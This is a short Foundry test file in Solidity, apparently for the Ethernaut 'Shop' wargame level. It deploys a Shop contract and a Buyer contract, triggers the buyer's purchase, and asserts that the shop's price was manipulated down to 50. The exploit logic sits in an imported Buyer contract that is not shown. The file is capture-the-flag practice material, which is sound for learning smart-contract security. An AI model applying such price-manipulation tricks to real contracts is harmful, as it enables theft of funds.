//SPDX-License-Identifier:MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../../src/levels/Level21_Shop.sol";
import "../../src/levels/Level21_Buyer.sol";

contract Level21Test is Test {
    Shop public shop;
    Buyer public buyer;

    function setUp() public {
        shop = new Shop();
        buyer = new Buyer();
    }

    function test_Exploit() public {
        console.log(shop.price());
        buyer.setShop(address(shop));
        buyer.buyprod();
        console.log(shop.price());

        assertEq(shop.price(), 50, "test failed");
    }
}
